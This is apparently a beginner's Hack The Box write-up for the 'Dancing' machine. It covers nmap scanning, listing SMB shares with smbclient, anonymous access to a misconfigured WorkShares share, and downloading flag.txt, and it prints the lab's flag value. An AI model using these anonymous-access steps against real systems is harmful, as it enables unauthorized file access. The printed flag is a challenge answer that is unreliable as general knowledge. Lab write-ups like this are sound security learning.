# 🔐 Hack The Box – Dancing Write-up

<escape>**Machine:**</escape> Dancing  
**Platform:** Hack The Box (HTB)  
**Difficulty:** Very Easy  
**Category:** SMB (Server Message Block)  
**Prepared by:** 0ne-nine9  

**Achievement:** [Hack The Box – Dancing](https://labs.hackthebox.com/achievement/machine/2309631/395)

---

## 📌 Introduction

Dancing is a beginner-friendly Hack The Box machine that introduces the **SMB (Server Message Block)** protocol.

SMB is a network communication protocol used to share files, folders, printers, and other resources between computers.

In this machine, we explore an improperly configured SMB share that allows anonymous access without valid credentials.

The objective is to enumerate SMB shares, access the available files, and retrieve the flag.

## 🔍 1. Enumeration

First, connect to the Hack The Box VPN using the downloaded OpenVPN configuration file.

Start with an Nmap scan to identify open ports and running services.

```bash
nmap -sV <TARGET_IP>
```

**Important finding:**

- Port 445 – SMB (Server Message Block)

Port 445 is commonly used for SMB communication.

## 🔎 2. SMB Enumeration

Use `smbclient` to list the available SMB shares.

```bash
smbclient -L //<TARGET_IP>/
```

When prompted for a password, press Enter to try anonymous access.

The following shares may be displayed:

- ADMIN$
- C$
- IPC$
- WorkShares

**Share explanation:**

- ADMIN$ – Administrative share.
- C$ – Administrative share for the C: drive.
- IPC$ – Used for inter-process communication.
- WorkShares – Custom shared folder.

## 🔓 3. Anonymous SMB Access

Try accessing the available shares without valid credentials.

```bash
smbclient //<TARGET_IP>/WorkShares
```

When prompted for a password, press Enter.

**Result:** Successfully connected to the WorkShares share without providing a password.

This indicates that the SMB share allows anonymous access.

## 📂 4. Directory Enumeration

Inside the SMB shell, list the available directories.

```bash
ls
```

The output shows two directories:

- Amy.J
- James.P

Navigate into the James.P directory.

```bash
cd James.P
```

List its contents.

```bash
ls
```

**Finding:** A file named `flag.txt` is available.

## 📥 5. Download the Flag

Use the `get` command to download the flag file from the remote SMB share.

```bash
get flag.txt
```

Exit the SMB shell.

```bash
exit
```

The downloaded file will be available in the local directory from which you started smbclient.

## 🚩 6. Retrieve the Flag

Read the downloaded file using the Linux `cat` command.

```bash
cat flag.txt
```

**Flag:**

```text
5f61c10dffbc77a704d76016a22f1664
```

<escape>## 🏆 Machine Completed!</escape>

Successfully accessed the SMB share anonymously, explored the directories, downloaded `flag.txt`, and retrieved the flag.

---

## 🧠 Key Learnings

1. Understanding the SMB protocol.
2. Identifying SMB services using Nmap.
3. Enumerating SMB shares using smbclient.
4. Understanding anonymous SMB authentication.
5. Navigating remote directories using `ls` and `cd`.
6. Downloading remote files using `get`.
7. Retrieving flags from Hack The Box machines.

## 🛠️ Tools Used

- Kali Linux
- OpenVPN
- Nmap
- SMBClient

---

**Learning Platform:** [Hack The Box](https://www.hackthebox.com/)

**Achievement:** [Dancing – Completed](https://labs.hackthebox.com/achievement/machine/2309631/395)
<img width="1272" height="897" alt="image" src="https://github.com/user-attachments/assets/52b135d8-3e2c-445a-974e-093522e71ba0" />





*This write-up documents my hands-on learning experience with SMB enumeration and anonymous file access.*
